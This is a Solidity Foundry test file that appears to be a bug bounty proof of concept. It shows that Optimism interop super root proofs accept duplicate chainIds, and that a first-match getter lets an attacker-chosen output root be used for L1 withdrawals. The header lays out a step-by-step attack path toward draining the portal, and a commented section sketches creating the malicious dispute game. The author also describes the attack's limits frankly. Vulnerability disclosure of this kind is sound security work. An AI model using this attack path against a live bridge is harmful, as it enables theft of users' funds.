/**
 * @title SuperRoot Duplicate ChainId PoC - Optimism Interop
 * @notice Detailed reproduction for bug bounty report.
 *
 * VULNERABILITY SUMMARY:
 * SuperRootProof (used for interop dispute games) does not enforce uniqueness of chainId.
 * rootClaimByChainId (used by OptimismPortal2 for withdrawals) returns the FIRST match.
 *
 * This allows an attacker to embed an arbitrary attacker-controlled output root for any chain
 * inside a super root claim, simply by putting the target chainId first with the malicious root.
 *
 * ATTACK PATH (high level for bounty):
 * 1. Craft SuperRootProof with duplicate entries for target chain (e.g. OP mainnet chainId).
 *    First entry  = malicious output root (chosen so messagePasserStorageRoot "contains"
 *                   the attacker's withdrawal).
 *    Second entry = whatever (or same).
 * 2. Create a Super*DisputeGame via DisputeGameFactory with rootClaim = hash(encode(super)).
 *    The on-chain initialize only checks hash binding → passes.
 * 3. If the game resolves to DEFENDER_WINS and isGameClaimValid(game) == true
 *    (proper + respected at creation + finalized), it becomes usable.
 * 4. Call OptimismPortal2.proveWithdrawalTransaction with the game index.
 *    Portal does: outputRootClaim = game.rootClaimByChainId(localChainId) → returns BAD root.
 *    Then verifies outputRootProof hash + merkle proof under the BAD messagePasser root.
 * 5. finalizeWithdrawalTransactionExternalProof drains ETH from Portal/ETHLockbox or bridged assets.
 *
 * LOCATIONS:
 * - Encoding.decodeSuperRootProof + encode : packages/contracts-bedrock/src/libraries/Encoding.sol:308
 * - rootClaimByChainId (first match)     : src/dispute/SuperFaultDisputeGame.sol:813
 *                                            (also SuperPermissionedDisputeGame, ZKDisputeGame)
 * - Portal usage                         : src/L1/OptimismPortal2.sol:419
 * - Game init hash check (insufficient)  : src/dispute/SuperFaultDisputeGame.sol:278
 * - No uniqueness anywhere in on-chain or many off-chain parsers.
 *
 * WHY THIS IS DANGEROUS FOR DRAIN:
 * - Withdrawals and bridge finalization on L1 ultimately trust the per-chain output root
 *   extracted from a resolved super dispute game.
 * - An attacker who controls the first entry for a chain effectively controls what "L2 state"
 *   the portal believes for that chain.
 *
 * LIMITATIONS / REALISM (honest assessment):
 * - Getting the malicious game to DEFENDER_WINS is non-trivial. Honest challengers using
 *   the real derivation + interop program should dispute it.
 * - If kona / cannon interop proof program also accepts dups or uses first-match without
 *   uniqueness invariant, the game can be defended.
 * - In practice this may be "missing critical invariant + potential root manipulation"
 *   rather than "guaranteed 2M$ drain today".
 * - Still high value for bounty because the assumption "a SuperRootProof is a unique
 *   chainId → outputRoot map" is broken on-chain and the portal blindly trusts the getter.
 *
 * This PoC demonstrates the on-chain acceptance and the direct consequence on the
 * value returned to the withdrawal prover.
 */

pragma solidity ^0.8.15;

import { Test } from "forge-std/Test.sol";
import { Encoding } from "src/libraries/Encoding.sol";
import { Hashing } from "src/libraries/Hashing.sol";
import { Types } from "src/libraries/Types.sol";
import { Claim } from "src/dispute/lib/Types.sol";
import { UnknownChainId } from "src/dispute/lib/Errors.sol";

/// @title SuperRootDuplicateChainId_PoC
/// @notice Reproduces the core flaw: duplicates accepted + first match wins.
contract SuperRootDuplicateChainId_PoC is Test {
    uint256 constant TARGET_CHAIN_ID = 10; // example target L2 chain

    function test_duplicateChainId_superRoot_firstMatch_wins() public pure {
        // ========== ATTACKER CRAFTS THE SUPER ROOT ==========
        // Attacker wants to make the portal believe a completely different L2 state
        // for TARGET_CHAIN_ID at a given timestamp.
        Types.OutputRootWithChainId[] memory roots = new Types.OutputRootWithChainId[](2);

        // First entry (wins for rootClaimByChainId)
        roots[0] = Types.OutputRootWithChainId({
            chainId: TARGET_CHAIN_ID,
            root: bytes32(uint256(0xbadbadbadbad)) // malicious output root chosen by attacker
        });

        // Second entry (duplicate) - can be anything, even the "real" one
        roots[1] = Types.OutputRootWithChainId({
            chainId: TARGET_CHAIN_ID,
            root: bytes32(uint256(0x600d600d600d)) // "honest" root
        });

        Types.SuperRootProof memory maliciousProof = Types.SuperRootProof({
            version: bytes1(uint8(1)),
            timestamp: 1_700_000_000,
            outputRoots: roots
        });

        // ========== ON-CHAIN ACCEPTS IT ==========
        bytes memory encoded = Encoding.encodeSuperRootProof(maliciousProof);

        // This does NOT revert. Duplicates are fully accepted.
        Types.SuperRootProof memory decoded = Encoding.decodeSuperRootProof(encoded);

        assertEq(decoded.outputRoots.length, 2, "dup super root accepted by decode");
        assertEq(decoded.outputRoots[0].chainId, TARGET_CHAIN_ID);
        assertEq(decoded.outputRoots[1].chainId, TARGET_CHAIN_ID);

        // Hash binding still holds (what the game init checks)
        bytes32 superHash = Hashing.hashSuperRootProof(decoded);
        assertEq(superHash, Hashing.hashSuperRootProof(maliciousProof), "hash roundtrip works with dups");

        // ========== THE FATAL GETTER ==========
        // This is exactly what OptimismPortal2 calls for super games.
        // It returns the FIRST match → attacker's bad root.
        bytes32 returnedRoot = _simulateRootClaimByChainId(decoded, TARGET_CHAIN_ID);

        assertEq(returnedRoot, bytes32(uint256(0xbadbadbadbad)), "rootClaimByChainId returns ATTACKER root");

        // If this super root was inside a resolved DEFENDER_WINS super dispute game,
        // the portal would accept withdrawals proven against 0xbad... instead of reality.
    }

    /// @dev Exact logic copied from SuperFaultDisputeGame / SuperPermissioned / ZK
    ///      (the public getter the portal relies on).
    function _simulateRootClaimByChainId(
        Types.SuperRootProof memory proof,
        uint256 chainId
    ) internal pure returns (bytes32) {
        for (uint256 i = 0; i < proof.outputRoots.length; i++) {
            if (proof.outputRoots[i].chainId == chainId) {
                return proof.outputRoots[i].root; // FIRST match - no uniqueness check
            }
        }
        revert UnknownChainId();
    }

    /// @notice Demonstrates that a real SuperFaultDisputeGame would accept the malicious extraData.
    ///         (Simplified - full init requires the whole dispute setup, but the critical check passes.)
    function test_gameInitHashCheck_passes_with_duplicates() public pure {
        // Build malicious proof exactly like an attacker would when calling
        // disputeGameFactory.create(gameType, rootClaim=hash, extraData=encoded)
        Types.OutputRootWithChainId[] memory roots = new Types.OutputRootWithChainId[](2);
        roots[0] = Types.OutputRootWithChainId({ chainId: TARGET_CHAIN_ID, root: bytes32(uint256(0xdeadbeef)) });
        roots[1] = Types.OutputRootWithChainId({ chainId: TARGET_CHAIN_ID, root: bytes32(uint256(0x13371337)) });

        Types.SuperRootProof memory badSuper = Types.SuperRootProof({
            version: bytes1(uint8(1)),
            timestamp: 1_800_000_000,
            outputRoots: roots
        });

        bytes memory extraData = Encoding.encodeSuperRootProof(badSuper);
        bytes32 rootClaim = Hashing.hashSuperRootProof(badSuper);

        // This is the ONLY check in SuperFaultDisputeGame.initialize for the super proof:
        Types.SuperRootProof memory decoded = Encoding.decodeSuperRootProof(extraData);
        assertEq(Hashing.hashSuperRootProof(decoded), rootClaim, "game would accept this malicious extraData");

        // Once the game is created and (hypothetically) resolves favorably,
        // anyone can call rootClaimByChainId and get 0xdeadbeef for TARGET_CHAIN_ID.
    }

    /// @notice Simulates the exact flow the portal uses.
    ///         With a resolved game containing the dup super, proveWithdrawal would accept
    ///         a withdrawal proven against the attacker's chosen root.
    function test_portal_would_accept_withdrawal_against_attacker_root() public pure {
        // Attacker's chosen malicious output root.
        // In real attack: this root's messagePasserStorageRoot contains the attacker's withdrawal hash.
        bytes32 attackerOutputRoot = bytes32(uint256(0xbadbadbadbad));
        bytes32 honestOutputRoot   = bytes32(uint256(0x600d600d600d));

        Types.OutputRootWithChainId[] memory roots = new Types.OutputRootWithChainId[](2);
        roots[0] = Types.OutputRootWithChainId({ chainId: TARGET_CHAIN_ID, root: attackerOutputRoot });
        roots[1] = Types.OutputRootWithChainId({ chainId: TARGET_CHAIN_ID, root: honestOutputRoot });

        Types.SuperRootProof memory proof = Types.SuperRootProof({
            version: bytes1(uint8(1)),
            timestamp: 1_900_000_000,
            outputRoots: roots
        });

        // What the portal does for super games:
        bytes32 rootUsedForWithdrawal = _simulateRootClaimByChainId(proof, TARGET_CHAIN_ID);

        // Assertion for the report: the portal will use the attacker's root.
        assertEq(rootUsedForWithdrawal, attackerOutputRoot);

        // At this point:
        // - Attacker provides _outputRootProof whose hash == attackerOutputRoot
        // - Attacker provides _withdrawalProof that the withdrawal exists under the messagePasserStorageRoot
        //   that belongs to attackerOutputRoot.
        // - proveWithdrawalTransaction succeeds.
        // - Later finalize drains the value.
    }

    // ============================================================
    // ADVANCED: Full game creation flow an attacker would use
    // ============================================================
    // In a real test environment with proper setup (as in SuperFaultDisputeGame_TestInit),
    // the attacker can do:
    //
    // Types.SuperRootProof memory bad = ...; // with dups as above
    // bytes memory extra = Encoding.encodeSuperRootProof(bad);
    // Claim rootClaim = Claim.wrap(Hashing.hashSuperRootProof(bad));
    //
    // ISuperFaultDisputeGame game = ISuperFaultDisputeGame(
    //     payable(disputeGameFactory.create{value: bond}(GAME_TYPE, rootClaim, extra))
    // );
    //
    // Then:
    // bytes32 stolenRoot = game.rootClaimByChainId(TARGET_CHAIN_ID).raw(); // == attacker's bad root
    //
    // This game can then be referenced by index in OptimismPortal2.proveWithdrawalTransaction.
    //
    // The PoC above proves the critical pieces (encode/decode + first match + init acceptance).
    // Full end-to-end with real resolve requires the fault proof actors, but the on-chain
    // acceptance surface is demonstrated.
}
